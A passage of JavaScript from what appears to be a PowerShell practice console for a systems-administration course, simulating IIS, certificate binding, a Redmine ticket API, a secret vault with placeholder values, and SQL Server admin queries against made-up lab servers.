      if (verb === 'start') p2.State = 'Started'; if (verb === 'stop') p2.State = 'Stopped';
      return ['"' + p2.Name + '" successfully ' + (verb === 'recycle' ? 'recycled' : verb === 'start' ? 'started' : 'stopped') + '.'];
    }
    if ((verb === 'start' || verb === 'stop') && obj === 'site') { var s3 = findSite(st, (opt('site.name') || a[2] || '').replace(/^"|"$/g, '')); if (!s3) return ['ERROR ( message:Cannot find SITE object. )']; s3.State = verb === 'start' ? 'Started' : 'Stopped'; return ['"' + s3.Name + '" successfully ' + verb + 'ed.']; }
    return ['The practice console knows: appcmd list site, list apppool, list app, add site, add apppool, set app, start/stop/recycle apppool, start/stop site.'];
  }, { app: true });

  // ---- certificates: import a renewed one, bind it, see what IIS serves ----
  def('Import-PfxCertificate', 'Imports a certificate and its private key from a .pfx file into a certificate store.', function (b) {
    var fp = toStr(b.get('FilePath', 0)), store = toStr(b.get('CertStoreLocation') || ''), pw = b.get('Password'), n = this.node(fp);
    if (!n) throw new PSError("Import-PfxCertificate : The system cannot find the file specified. '" + fp + "'");
    if (!/^cert:\\localmachine\\my$/i.test(store.replace(/\\$/, ''))) throw new PSError('Import-PfxCertificate : For a web server certificate, use -CertStoreLocation Cert:\\LocalMachine\\My');
    if (!pw || pw.__type !== 'SecureString' || pw.__plain !== 'pfx-pass-not-real') throw new PSError('Import-PfxCertificate : The PFX file you are trying to import requires either a different password or membership in an Active Directory principal to which it is protected.' + (pw && pw.__type !== 'SecureString' ? ' (-Password wants a SecureString.)' : ''));
    var now = new Date(), na = new Date(now.getTime()); na.setDate(na.getDate() + 395); var nb = new Date(now.getTime()); nb.setDate(nb.getDate() - 1);
    var c = { __type: 'Cert', Thumbprint: '4D5E6F708192A3B4C5D6E7F8091A2B3C4D5E6F70', Subject: 'CN=lab-web01.lab.local', Issuer: 'CN=Lab Issuing CA', NotBefore: nb, NotAfter: na, HasPrivateKey: true, FriendlyName: 'Lab web certificate 2027', SerialNumber: '6100000044ABCDEF', DnsNameList: ['lab-web01.lab.local', 'lab-web01'], EnhancedKeyUsageList: ['Server Authentication (1.3.6.1.5.5.7.3.1)'] };
    var list = this.certs; if (!list.some(function (x) { return x.Thumbprint === c.Thumbprint; })) list.push(c);
    return c;
  });
  def('netsh', 'Network shell (an older program). Here: netsh http show sslcert, to see which certificate each https binding uses.', function (b) {
    var a = appArgs(this, b).map(function (x) { return x.toLowerCase(); }), st = this.iis(curHost(this));
    if (a[0] !== 'http' || a[1] !== 'show' || a[2] !== 'sslcert') return ['The practice console knows: netsh http show sslcert   (optionally hostnameport=NAME:443)'];
    if (!st) return ['', 'SSL Certificate bindings:', '-------------------------', '', ''];
    var want = (a.filter(function (x) { return /^hostnameport=/.test(x); })[0] || '').replace(/^hostnameport=/, '');
    var out = ['', 'SSL Certificate bindings:', '-------------------------', ''];
    st.sites.forEach(function (s) { s.bindings.forEach(function (bd) {
      if (bd.protocol !== 'https') return;
      var parts = bd.bindingInformation.split(':'), hp = parts[2] + ':' + parts[1];
      if (want && want !== hp.toLowerCase()) return;
      out.push('    Hostname:port                : ' + hp, '    Certificate Hash             : ' + bd.certificateHash.toLowerCase(), '    Application ID               : {4dc3e181-e14b-4a21-b022-59fc669b0914}',
        '    Certificate Store Name       : ' + (bd.certificateStoreName || 'My'), '    Verify Client Certificate Revocation : Enabled', '    Ctl Store Name               : (null)', '    DS Mapper Usage              : Disabled', '    Negotiate Client Certificate : Disabled', '');
    }); });
    if (out.length === 4) out.push('The system cannot find the file specified.', '');
    return out;
  }, { app: true });
  var _callMethodSA = Session.prototype.callMethod;
  Session.prototype.callMethod = function (e) {
    var obj = (e && e.o && e.o.t !== 'static' && !(e.o.t === 'member' && e.o.o && e.o.o.t === 'typelit')) ? this.evalExpr(e.o) : null;
    if (obj && obj.__type === 'WebBinding' && obj.__bind) {
      var mn = String(e.name || '').toLowerCase(), args = (e.args || []).map(function (x) { return this.evalExpr(x); }, this), bd = obj.__bind;
      if (mn === 'addsslcertificate') {
        var th = toStr(args[0]).toUpperCase();
        if (!this.certs.some(function (c) { return c.Thumbprint === th; })) throw new PSError('Exception calling "AddSslCertificate" with "2" argument(s): "A specified logon session does not exist. It may already have been terminated." (No certificate with thumbprint ' + th + ' in Cert:\\LocalMachine\\My.)');
        bd.certificateHash = th; bd.certificateStoreName = toStr(args[1] || 'My'); obj.certificateHash = th; return null;
      }
      if (mn === 'removesslcertificate') { bd.certificateHash = ''; obj.certificateHash = ''; return null; }
    }
    return _callMethodSA.call(this, e);
  };

  // ---- web sites answering (Invoke-WebRequest to the lab sites) ----
  function siteResponse(session, cmdName, uri) {
    var m = /^(https?):\/\/(lab-web0[12])(\.lab\.local)?(:\d+)?(\/[^?#]*)?/i.exec(uri);
    if (!m) return null;
    var h = m[2].toUpperCase(), scheme = m[1].toLowerCase(), port = m[4] ? Number(m[4].substr(1)) : (scheme === 'https' ? 443 : 80), path = (m[5] || '/').toLowerCase();
    if (port === 80 && scheme === 'http' && /^\/api/.test(path)) return null;
    var st = session.iis(h), site = null;
    st.sites.forEach(function (s) { s.bindings.forEach(function (bd) { var p = bd.bindingInformation.split(':'); if (bd.protocol === scheme && Number(p[1]) === port && (!p[2] || p[2].split('.')[0] === h.toLowerCase())) site = s; }); });
    if (!site) throw new PSError(cmdName + ' : Unable to connect to the remote server');
    if (site.State !== 'Started') throw new PSError(cmdName + ' : Unable to connect to the remote server');
    var pool = findPool(st, site.pool);
    if (site.Name === 'LabApp') {
      if (pool.State === 'Started' && !session.labAppHealthy(h)) {
        pool.State = 'Stopped';
        session.addEvent(h, 'Application', 'Error', 'LabApp', 1000, 'LabApp failed to start: Cannot open database "LabAp" requested by the login. The login failed.');
        session.addEvent(h, 'System', 'Error', 'Microsoft-Windows-WAS', 5002, "Application pool 'LabAppPool' is being automatically disabled due to a series of failures in the process(es) serving that application pool.");
      }
      if (pool.State !== 'Started') throw new PSError(cmdName + ' : The remote server returned an error: (503) Server Unavailable.');
      if (/^\/reports/.test(path)) {
        var wc = withHost(session, h, function () { return session.node('C:\\inetpub\\LabApp\\reports\\web.config'); });
        var good = wc && /<\/configuration>\s*$/.test(wc.content) && (wc.content.match(/<configuration>/g) || []).length === 1;
        if (!good) throw new PSError(cmdName + ' : The remote server returned an error: (500) Internal Server Error.');
      }
    } else if (pool.State !== 'Started') throw new PSError(cmdName + ' : The remote server returned an error: (503) Server Unavailable.');
    var body = site.Name === 'LabApp' ? '<!DOCTYPE html><html><head><title>LabApp</title></head><body><h1>LabApp' + (/^\/reports/.test(path) ? ' reports' : '') + '</h1></body></html>' : '<!DOCTYPE html><html><head><title>IIS Windows Server</title></head><body></body></html>';
    return { status: 200, text: body, html: true };
  }

  // ---- Redmine (http://lab-redmine) REST API ----
  Session.prototype.redmine = function () {
    if (this._rm) return this._rm;
    var t = function (d, hh) { var x = daysAgo(d); x.setHours(hh || 10, 5, 0, 0); return x.toISOString().replace(/\.\d+Z$/, 'Z'); };
    var u = function (n) { return { id: n === 'Test' ? 7 : n === 'Dana Ortiz' ? 3 : 5, name: n }; };
    var issue = function (id, status, subject, desc, author, assignee, created, closed, journals) {
      return { id: id, project: { id: 1, name: 'Lab Servers' }, tracker: { id: 1, name: status === 'Closed' ? 'Incident' : 'Support' }, status: { id: status === 'Closed' ? 5 : status === 'In Progress' ? 2 : 1, name: status }, priority: { id: 2, name: 'Normal' },
        author: u(author), assigned_to: u(assignee), subject: subject, description: desc, created_on: t(created), updated_on: t(closed || 0), closed_on: closed !== null ? t(closed) : null, journals: journals || [], attachments: [] };
    };
    this._rm = {
      nextId: 105, nextUpload: 7,
      issues: [
        issue(88, 'Closed', 'LAB-WEB02: LabApp returns 503 after config push (LabAppPool disabled)', 'SolarWinds HTTP monitor for LabApp on LAB-WEB02 went down after the 2.3 config push. LAB-WEB01 was fine.', 'Dana Ortiz', 'Dana Ortiz', 140, 139,
          [{ id: 801, user: u('Dana Ortiz'), notes: 'System log: WAS 5002, LabAppPool disabled after rapid failures. Application log: LabApp 1000, cannot open database. appsettings.json on LAB-WEB02 had the database name mistyped.', created_on: t(140, 11) },
           { id: 802, user: u('Dana Ortiz'), notes: 'Fix: corrected Database.Name in C:\\inetpub\\LabApp\\appsettings.json on LAB-WEB02 (kept a .bak), ran Start-WebAppPool LabAppPool. Verified 200 from http://lab-web02:8080/ and http://lab-web01:8080/. Checked both web servers by name.', created_on: t(139, 9) },
           { id: 803, user: u('Dana Ortiz'), notes: 'Cause: the deploy job copies appsettings.json by hand per server. Prevention: compare the file on every web server after a push (hash or a JSON check) before closing.', created_on: t(139, 9) }]),
        issue(91, 'Closed', 'LAB-WEB02: C: drive over 90% (IIS logs not cleaned up)', 'SolarWinds volume alert: C:\\ on LAB-WEB02 at 92%. Low disk space on the web server.', 'Sam Lee', 'Sam Lee', 70, 69,
          [{ id: 901, user: u('Sam Lee'), notes: 'Largest folder: C:\\inetpub\\logs\\LogFiles\\W3SVC2 (about 10 GB). Retention says 30 days.', created_on: t(70, 9) },
           { id: 902, user: u('Sam Lee'), notes: 'Fix: removed IIS logs older than 30 days on LAB-WEB02 with Clear-OldIisLogs.ps1, ran with -WhatIf first (output attached). C: back to 83%. Alert cleared at 10:40.', created_on: t(69, 10) },
           { id: 903, user: u('Sam Lee'), notes: 'Follow-up: the scheduled cleanup task was never created on LAB-WEB02 (it exists on LAB-WEB01). Created it. Checked both web servers by name.', created_on: t(69, 11) }]),
        issue(96, 'Open', 'Weekly health check: all lab servers', 'Post the weekly health check results for LAB-WEB01, LAB-WEB02 and LAB-SQL01 here, one line per server.', 'Dana Ortiz', 'Test', 3, null, []),
        issue(101, 'In Progress', 'LAB-WEB01: Lab Monitoring Agent keeps stopping', 'SolarWinds shows LAB-WEB01 as "agent not responding" on and off since this morning.', 'Sam Lee', 'Test', 0, null, []),
        issue(104, 'New', 'Deploy LabApp 2.4 to LAB-WEB01 and LAB-WEB02', 'Copy the 2.4 package to both web servers. Verify every file by hash on both.', 'Dana Ortiz', 'Test', 1, null, [])
      ]
    };
    this._rm.issues.forEach(function (i) { i.__closed = i.status.name === 'Closed'; });
    return this._rm;
  };
  function rmIssueOut(i, include) {
    var o = {}; ['id', 'project', 'tracker', 'status', 'priority', 'author', 'assigned_to', 'subject', 'description', 'created_on', 'updated_on', 'closed_on'].forEach(function (k) { o[k] = i[k]; });
    if (include && /journals/.test(include)) o.journals = i.journals; if (include && /attachments/.test(include)) o.attachments = i.attachments;
    return o;
  }
  function plainBody(v) {
    if (v && v.__hash) { var o = {}; Object.keys(v.__data).forEach(function (k) { o[v.__keys[k]] = plainBody(v.__data[k]); }); return o; }
    if (isArr(v)) return v.map(plainBody);
    if (v && v.__type === 'PSCustomObject') { var p = {}; propKeys(v).forEach(function (k) { p[k] = plainBody(v[k]); }); return p; }
    return v;
  }
  Session.prototype.redmineCall = function (b, cmdName) {
    var uri = toStr(b.get('Uri', 0)), method = toStr(b.get('Method') || 'GET').toUpperCase();
    var m = /^https?:\/\/lab-redmine(\.lab\.local)?(:\d+)?(\/[^?#]*)?(\?[^#]*)?$/i.exec(uri);
    var path = (m[3] || '/').replace(/\/+$/, '').toLowerCase(), q = {};
    (m[4] || '').replace(/^\?/, '').split('&').forEach(function (kv) { if (!kv) return; var i = kv.indexOf('='); q[decodeURIComponent(kv.substr(0, i < 0 ? kv.length : i)).toLowerCase()] = i < 0 ? '' : decodeURIComponent(kv.substr(i + 1).replace(/\+/g, ' ')); });
    var headers = b.get('Headers'), key = null;
    if (headers && headers.__hash) Object.keys(headers.__data).forEach(function (k) { if (k === 'x-redmine-api-key') key = headers.__data[k]; });
    if (key && key.__type === 'SecureString') throw new PSError(cmdName + ' : The remote server returned an error: (401) Unauthorized. (The header held a SecureString object, not the key text. Use Get-Secret -AsPlainText just before the call.)');
    if (toStr(key) !== 'lab-redmine-key-not-real') throw new PSError(cmdName + ' : The remote server returned an error: (401) Unauthorized.' + (key ? '' : ' (Redmine wants the key in an X-Redmine-API-Key header. Your key is in the vault as LabRedmineKey.)'));
    var rm = this.redmine(), self = this;
    var body = function () {
      var raw = b.get('Body');
      if (raw === undefined) throw new PSError(cmdName + ' : The remote server returned an error: (422) Unprocessable Entity. (Send the change as JSON with -Body and -ContentType \'application/json\'.)');
      if (raw && (raw.__hash || raw.__type === 'PSCustomObject')) return plainBody(raw);
      try { return JSON.parse(toStr(raw)); } catch (ex) { throw new PSError(cmdName + ' : The remote server returned an error: (400) Bad Request. (The body is not valid JSON. Build it with ConvertTo-Json -Depth 4.)'); }
    };
    if (path === '/uploads.json' && method === 'POST') {
      var inf = b.get('InFile'); if (inf === undefined) throw new PSError(cmdName + ' : The remote server returned an error: (422) Unprocessable Entity. (Send the file with -InFile and -ContentType \'application/octet-stream\'.)');
      var fn = this.node(inf); if (!fn) throw new PSError(cmdName + " : Could not find file '" + this.resolvePath(inf) + "'.");
      var tok = rm.nextUpload++ + '.' + fakeHash(fn.path + rm.nextUpload, 40).toLowerCase();
      rm.pendingUploads = rm.pendingUploads || {}; rm.pendingUploads[tok] = { size: fn.size || fn.content.length, name: this.leafOf(fn.path) };
      return { status: 201, body: { upload: { id: rm.nextUpload - 1, token: tok } } };
    }
    if (path === '/search.json') {
      var words = toStr(q.q || '').toLowerCase().split(/\s+/).filter(Boolean);
      var hits = rm.issues.filter(function (i) { var text = (i.subject + ' ' + i.description + ' ' + i.journals.map(function (j) { return j.notes; }).join(' ')).toLowerCase(); return words.length && words.every(function (w) { return text.indexOf(w) >= 0; }); });
      return { status: 200, body: { results: hits.map(function (i) { return { id: i.id, title: 'Issue #' + i.id + ' (' + i.status.name + '): ' + i.subject, type: i.__closed ? 'issue-closed' : 'issue', url: 'http://lab-redmine/issues/' + i.id, description: i.description, datetime: i.updated_on }; }), total_count: hits.length, offset: 0, limit: 25 } };
    }
    if (path === '/issues.json') {
      if (method === 'POST') {
        var nb = body().issue; if (!nb || !nb.subject) throw new PSError(cmdName + ' : The remote server returned an error: (422) Unprocessable Entity. (A new issue needs issue.subject and issue.project_id.)');
        var ni = { id: rm.nextId++, project: { id: 1, name: 'Lab Servers' }, tracker: { id: 3, name: 'Support' }, status: { id: 1, name: 'New' }, priority: { id: 2, name: 'Normal' }, author: { id: 7, name: 'Test' }, assigned_to: { id: 7, name: 'Test' },
          subject: toStr(nb.subject), description: toStr(nb.description || ''), created_on: new Date().toISOString().replace(/\.\d+Z$/, 'Z'), updated_on: new Date().toISOString().replace(/\.\d+Z$/, 'Z'), closed_on: null, journals: [], attachments: [] };
        rm.issues.push(ni); return { status: 201, body: { issue: rmIssueOut(ni) } };
      }
      var list = rm.issues.slice(), sid = toStr(q.status_id || 'open');
      if (sid === 'open') list = list.filter(function (i) { return !i.__closed; }); else if (sid === 'closed') list = list.filter(function (i) { return i.__closed; });
      if (q.subject && /^~/.test(q.subject)) { var w = q.subject.substr(1).toLowerCase(); list = list.filter(function (i) { return i.subject.toLowerCase().indexOf(w) >= 0; }); }
      if (q.assigned_to_id === 'me') list = list.filter(function (i) { return i.assigned_to.name === 'Test'; });
      return { status: 200, body: { issues: list.map(function (i) { return rmIssueOut(i); }), total_count: list.length, offset: 0, limit: 25 } };
    }
    var one = /^\/issues\/(\d+)\.json$/.exec(path);
    if (one) {
      var it = rm.issues.filter(function (i) { return i.id === Number(one[1]); })[0];
      if (!it) throw new PSError(cmdName + ' : The remote server returned an error: (404) Not Found.');
      if (method === 'GET') return { status: 200, body: { issue: rmIssueOut(it, q.include || '') } };
      if (method === 'PUT') {
        var ch = body().issue || {}, now = new Date().toISOString().replace(/\.\d+Z$/, 'Z');
        if (ch.uploads) toArr(ch.uploads).forEach(function (up) {
          var p = (rm.pendingUploads || {})[toStr(up.token)];
          if (!p) throw new PSError(cmdName + ' : The remote server returned an error: (422) Unprocessable Entity. (Unknown upload token: upload the file to /uploads.json first and use the token it returns.)');
          it.attachments.push({ id: 300 + it.attachments.length, filename: toStr(up.filename || p.name), filesize: p.size, content_type: toStr(up.content_type || 'application/octet-stream'), author: { id: 7, name: 'Test' }, created_on: now });
        });
        if (ch.notes) it.journals.push({ id: 1000 + it.journals.length, user: { id: 7, name: 'Test' }, notes: toStr(ch.notes), created_on: now });
        if (ch.status_id !== undefined) { var sidn = Number(ch.status_id), names = { 1: 'New', 2: 'In Progress', 3: 'Resolved', 5: 'Closed' }; it.status = { id: sidn, name: names[sidn] || 'New' }; it.__closed = sidn === 5; if (it.__closed) it.closed_on = now; }
        it.updated_on = now; void self;
        return { status: 204, body: null };
      }
      throw new PSError(cmdName + ' : The remote server returned an error: (405) Method Not Allowed.');
    }
    if (path === '/projects.json') return { status: 200, body: { projects: [{ id: 1, name: 'Lab Servers', identifier: 'lab' }], total_count: 1 } };
    throw new PSError(cmdName + ' : The remote server returned an error: (404) Not Found.');
  };

  // ---- route web calls: Redmine, the lab sites, then the lab API ----
  var _apiCallSA = Session.prototype.apiCall;
  Session.prototype.apiCall = function (b, cmdName) {
    var uri = toStr(b.get('Uri', 0));
    if (/^https?:\/\/lab-redmine(\.lab\.local)?([:\/?]|$)/i.test(uri)) return this.redmineCall(b, cmdName);
    var r = siteResponse(this, cmdName, uri);
    if (r) return r;
    return _apiCallSA.call(this, b, cmdName);
  };
  var _irmSA = COMMANDS['invoke-restmethod'].impl;
  COMMANDS['invoke-restmethod'].impl = function (b, input, ctx) {
    var uri = toStr(b.get('Uri', 0));
    if (/^https?:\/\/lab-redmine/i.test(uri) || siteLike(uri)) {
      var r = this.apiCall(b, 'Invoke-RestMethod');
      if (r.html) return r.text;
      if (r.body === null) return [];
      var v = fromJsonVal(JSON.parse(JSON.stringify(r.body))); return isArr(v) ? [v] : v;
    }
    return _irmSA.call(this, b, input, ctx);
  };
  function siteLike(uri) { return /^https?:\/\/lab-web0[12](\.lab\.local)?(:\d+)?/i.test(uri) && !/^http:\/\/lab-web01(\.lab\.local)?\/api/i.test(uri); }
  var _iwrSA = COMMANDS['invoke-webrequest'].impl;
  COMMANDS['invoke-webrequest'].impl = function (b, input, ctx) {
    var uri = toStr(b.get('Uri', 0));
    if (/^https?:\/\/lab-redmine/i.test(uri) || siteLike(uri)) {
      var r = this.apiCall(b, 'Invoke-WebRequest'), text = r.html ? r.text : (r.body === null ? '' : JSON.stringify(r.body));
      var h = newHash(); [['Content-Type', r.html ? 'text/html' : 'application/json; charset=utf-8'], ['Server', 'Microsoft-IIS/10.0'], ['Content-Length', String(text.length)]].forEach(function (x) { h.__data[x[0].toLowerCase()] = x[1]; h.__keys[x[0].toLowerCase()] = x[0]; });
      var desc = { 200: 'OK', 201: 'Created', 204: 'No Content' }[r.status] || 'OK';
      return { __type: 'WebResponse', StatusCode: r.status, StatusDescription: desc, Content: text, RawContent: 'HTTP/1.1 ' + r.status + ' ' + desc + '\r\n\r\n' + text, Headers: h, RawContentLength: text.length };
    }
    return _iwrSA.call(this, b, input, ctx);
  };

  // ---- the vault also holds the Redmine key and the certificate password ----
  var _vaultSA = Session.prototype.vault;
  Session.prototype.vault = function () {
    var v = _vaultSA.call(this);
    if (!v.labredminekey) v.labredminekey = { Name: 'LabRedmineKey', Type: 'SecureString', value: secure('lab-redmine-key-not-real'), Metadata: 'Your Redmine API key (My account > API access key)' };
    if (!v.labpfxpassword) v.labpfxpassword = { Name: 'LabPfxPassword', Type: 'SecureString', value: secure('pfx-pass-not-real'), Metadata: 'Password for the renewed LabApp certificate file' };
    return v;
  };

  // ---- SQL Server (Invoke-Sqlcmd from the SqlServer module) ----
  Session.prototype.sqlDbs = function () {
    if (!this._sqldb) this._sqldb = [['master', 'ONLINE', 'SIMPLE'], ['tempdb', 'ONLINE', 'SIMPLE'], ['model', 'ONLINE', 'FULL'], ['msdb', 'ONLINE', 'SIMPLE'], ['LabApp', 'ONLINE', 'FULL'], ['LabReports', 'ONLINE', 'SIMPLE']];
    return this._sqldb;
  };
  function row(o) { o.__type = 'DataRow'; return o; }
  def('Invoke-Sqlcmd', 'Runs a SQL query against a SQL Server and gives back rows as objects (SqlServer module).', function (b) {
    var srv = toStr(b.get('ServerInstance') || ''), db = toStr(b.get('Database') || 'master'), qtext = b.has('Query') ? toStr(b.get('Query', 0)) : null, self = this;
    if (qtext === null && b.has('InputFile')) { var f = this.node(b.get('InputFile')); if (!f) throw new PSError("Invoke-Sqlcmd : Could not find file '" + toStr(b.get('InputFile')) + "'."); qtext = f.content; }
    if (qtext === null && b.pos.length) qtext = toStr(b.get('', 0));
    if (!srv) srv = curHost(this);
    var host = srv.split('\\')[0].split(',')[0].toLowerCase(), enc = toStr(b.get('Encrypt') || 'Mandatory').toLowerCase(), trust = b.sw('TrustServerCertificate');
    if (/^(192\.0\.2\.|198\.51\.100\.|10\.10\.20\.)/.test(host) && enc !== 'optional' && !trust) throw new PSError('Invoke-Sqlcmd : A connection was successfully established with the server, but then an error occurred during the pre-login handshake. (provider: SSL Provider, error: 0 - The target principal name is incorrect.) (The certificate on LAB-SQL01 names lab-sql01.lab.local, not an IP address. Connect by name.)');
    if (!/^(lab-sql01|lab-sql01\.lab\.local|10\.10\.20\.23)$/.test(host)) throw new PSError('Invoke-Sqlcmd : A network-related or instance-specific error occurred while establishing a connection to SQL Server. The server was not found or was not accessible. Verify that the instance name is correct and that SQL Server is configured to allow remote connections.');
    if (!qtext) throw new PSError('Invoke-Sqlcmd needs a -Query, like: Invoke-Sqlcmd -ServerInstance LAB-SQL01 -Query "SELECT @@VERSION"');
    var q = qtext.replace(/\s+/g, ' ').trim(), ql = q.toLowerCase(), dbs = this.sqlDbs(), verbose = b.sw('Verbose');
    var say = function (t) { if (verbose) self.emitText('VERBOSE: ' + t, 'warn'); };
    var dbExists = function (n) { return dbs.some(function (d) { return d[0].toLowerCase() === n.toLowerCase(); }); };
    if (!dbExists(db)) throw new PSError('Invoke-Sqlcmd : Cannot open database "' + db + '" requested by the login. The login failed.');
    if (/@@version/.test(ql)) return row({ Column1: 'Microsoft SQL Server 2022 (RTM-CU16) (KB5048033) - 16.0.4165.4 (X64) Nov  6 2026 19:24:49 Copyright (C) 2022 Microsoft Corporation Standard Edition (64-bit) on Windows Server 2022 Standard 10.0 <X64> (Build 20348: ) (Hypervisor)' });
    if (/@@servername/.test(ql)) return row({ Column1: 'LAB-SQL01' });
    if (/^select 1\b/.test(ql)) return row({ Column1: 1 });
    if (/backupset/.test(ql)) {
      var bk = function (n, hours, log) { var f = new Date(Date.now() - hours * 3600000); f.setMinutes(30, 0, 0); var l = log === null ? null : new Date(Date.now() - log * 60000); return row({ DatabaseName: n, LastFull: f, LastLog: l, HoursSinceFull: Math.round((Date.now() - f.getTime()) / 3600000) }); };
      return [bk('LabApp', 21, 15), bk('LabReports', 9 * 24 + 21, null), bk('master', 20, null), bk('model', 20, null), bk('msdb', 20, null)];
    }
    if (/from sys\.databases/.test(ql)) return dbs.map(function (d) { return row({ name: d[0], state_desc: d[1], recovery_model_desc: d[2] }); });
    if (/dm_os_volume_stats|xp_fixeddrives/.test(ql)) return [row({ Drive: 'C:\\', TotalGB: 99.51, FreeGB: 58.31, PctFree: 58.6 }), row({ Drive: 'D:\\', TotalGB: 200.0, FreeGB: 44.0, PctFree: 22.0 })];
    if (/sysjobhistory|sysjobs/.test(ql)) {
      var jt = daysAgo(1); jt.setHours(2, 0, 0, 0);
      return [row({ JobName: 'LabReports - Nightly load', RunTime: jt, Status: 'Failed', Message: 'Executed as user: LAB\\svc-sqlagent. Cannot open database "LabReports_Stage" requested by the login. The login failed. [SQLSTATE 42000] (Error 4060). The step failed.' })];
    }
    if (/server_principals/.test(ql)) return [['sa', 'SQL_LOGIN', true], ['LAB\\Lab Admins', 'WINDOWS_GROUP', false], ['LAB\\svc-report', 'WINDOWS_LOGIN', false], ['LAB\\LAB-WEB01$', 'WINDOWS_LOGIN', false], ['LAB\\LAB-WEB02$', 'WINDOWS_LOGIN', false], ['labreport_ro', 'SQL_LOGIN', false]]
      .map(function (p) { return row({ name: p[0], type_desc: p[1], is_disabled: p[2] }); });
    if (/^restore verifyonly/.test(ql)) { var vf = /disk\s*=\s*n?'([^']+)'/i.exec(q); if (!vf || !withHost(self, 'LAB-SQL01', function () { return self.node(vf[1]); })) throw new PSError('Invoke-Sqlcmd : Cannot open backup device \'' + (vf ? vf[1] : '') + '\'. Operating system error 2(The system cannot find the file specified.).'); say('The backup set on file 1 is valid.'); return []; }
    var rs = /^restore database \[?([\w]+)\]? from disk\s*=\s*n?'([^']+)'(.*)$/i.exec(q);
    if (rs) {
      var target = rs[1], file = rs[2], rest = rs[3] || '';
      if (!withHost(self, 'LAB-SQL01', function () { return self.node(file); })) throw new PSError("Invoke-Sqlcmd : Cannot open backup device '" + file + "'. Operating system error 2(The system cannot find the file specified.).");
      if (dbExists(target)) throw new PSError("Invoke-Sqlcmd : Exclusive access could not be obtained because the database is in use. RESTORE DATABASE is terminating abnormally. (Never practice a restore over a live database: restore to a new name, like " + target + '_RestoreTest, WITH MOVE.)');
      if (!/\bmove\b/i.test(rest)) throw new PSError("Invoke-Sqlcmd : The file 'D:\\SQLData\\LabReports.mdf' cannot be overwritten.  It is being used by database 'LabReports'. RESTORE DATABASE is terminating abnormally. (Use WITH MOVE to give the test copy its own file names.)");
      dbs.push([target, 'ONLINE', 'SIMPLE']);
      say("Processed 50424 pages for database '" + target + "', file 'LabReports' on file 1."); say("Processed 2 pages for database '" + target + "', file 'LabReports_log' on file 1.");
      say('RESTORE DATABASE successfully processed 50426 pages in 2.913 seconds (135.236 MB/sec).');
      return [];
    }
    var dr = /^drop database \[?([\w]+)\]?/i.exec(q);
    if (dr) { if (!/restoretest|_test/i.test(dr[1])) throw new PSError('Invoke-Sqlcmd : The practice console only drops test copies (names with RestoreTest). Dropping a real database is not something to practice on.'); this._sqldb = dbs.filter(function (d) { return d[0].toLowerCase() !== dr[1].toLowerCase(); }); return []; }
    if (/^dbcc checkdb/.test(ql)) { var cd = /checkdb\s*\(\s*\[?(\w+)\]?/i.exec(q); var cn = cd ? cd[1] : db; say('DBCC results for \'' + cn + '\'.'); say("CHECKDB found 0 allocation errors and 0 consistency errors in database '" + cn + "'."); say('DBCC execution completed. If DBCC printed error messages, contact your system administrator.'); return []; }
    if (/count\(\*\).*reportruns/.test(ql)) return row({ Rows: /restoretest/i.test(db) ? 42817 : 42817 + 96 * 9 });
    if (/^backup database/.test(ql)) { say('Processed 50424 pages for database, file on file 1.'); say('BACKUP DATABASE successfully processed 50426 pages in 3.102 seconds (127.004 MB/sec).'); return []; }
    if (/xp_readerrorlog|sp_readerrorlog/.test(ql)) {
      var lt = function (m) { return new Date(Date.now() - m * 60000); };
      return [row({ LogDate: lt(60 * 20 + 2), ProcessInfo: 'Logon', Text: "Login failed for user 'LAB\\svc-sqlagent'. Reason: Failed to open the explicitly specified database 'LabReports_Stage'. [CLIENT: <local machine>]" }),
        row({ LogDate: lt(60 * 24 * 3), ProcessInfo: 'Backup', Text: 'Database backed up. Database: LabApp, creation date(time): 2026/03/02(10:11:12), pages dumped: 157402.' }),
        row({ LogDate: lt(60 * 24 * 35), ProcessInfo: 'Server', Text: 'SQL Server is starting at normal priority base (=7). This is an informational message only. No user action is required.' })].filter(function (r) { var fm = /readerrorlog[^']*n?'([^']+)'/i.exec(q); return !fm || r.Text.toLowerCase().indexOf(fm[1].toLowerCase()) >= 0; });
    }
    throw new PSError('Invoke-Sqlcmd : The practice console answers a set of everyday admin queries (version, sys.databases, last backups from msdb, disk space, failed jobs, logins, the error log, RESTORE VERIFYONLY, RESTORE DATABASE ... WITH MOVE, DBCC CHECKDB). Try this one against your lab SQL Server.', 'unsupported');
  });
  DEFAULT_PROPS.DataRow = null;



  // =====================================================================
  //  ACAS lab: a pretend Tenable.sc at https://lab-acas (REST API), the
  //  scan findings it reports for the lab servers, and the settings that
  //  change them. Every host, finding, plugin above 900000, CVE, IAVA and
  //  score here is made up for the course.
  // =====================================================================

  // [DateTimeOffset]::FromUnixTimeSeconds(n): Tenable.sc gives times as Unix seconds.
  var _staticMemberAC = Session.prototype.staticMember;
  Session.prototype.staticMember = function (type, name) {
    var t = type.toLowerCase().replace(/^system\./, ''), n = name.toLowerCase();
    if (t === 'datetimeoffset' && (n === 'fromunixtimeseconds' || n === 'fromunixtimemilliseconds')) {
      var ms = n === 'fromunixtimeseconds' ? 1000 : 1;
      return { __type: 'StaticMethod', fn: function (x) { var d = new Date(Number(x) * ms); return { __type: 'DateTimeOffset', DateTime: d, LocalDateTime: d, UtcDateTime: d, Date: new Date(d.getFullYear(), d.getMonth(), d.getDate()) }; } };
    }
    if (t === 'datetimeoffset' && n === 'now') { var dn = new Date(); return { __type: 'DateTimeOffset', DateTime: dn, LocalDateTime: dn, UtcDateTime: dn }; }
    return _staticMemberAC.call(this, type, name);
  };
  DEFAULT_PROPS.DateTimeOffset = ['DateTime', 'LocalDateTime'];
  var _callMethodAC = Session.prototype.callMethod;
  Session.prototype.callMethod = function (e) {
    var nm = toStr(e.name).toLowerCase();
    if (nm === 'tounixtimeseconds' || nm === 'tolocaltime' || nm === 'touniversaltime') {
      var o = this.evalExpr(e.o);
      if (o && o.__type === 'DateTimeOffset' && nm === 'tounixtimeseconds') return Math.floor(o.DateTime.getTime() / 1000);
      if (isDate(o) && nm !== 'tounixtimeseconds') return o;
    }
    return _callMethodAC.call(this, e);
  };

  // ---- Set-Service, and services that are disabled refuse to start ----
  KNOWN_PARAMS['start-service'] = 'name displayname inputobject passthru include exclude whatif confirm'.split(' ');
  KNOWN_PARAMS['restart-service'] = 'name displayname inputobject force passthru include exclude whatif confirm'.split(' ');
  def('Set-Service', 'Changes a service: its startup type, or starts and stops it. Add -ComputerName for other servers.', function (b, input) {
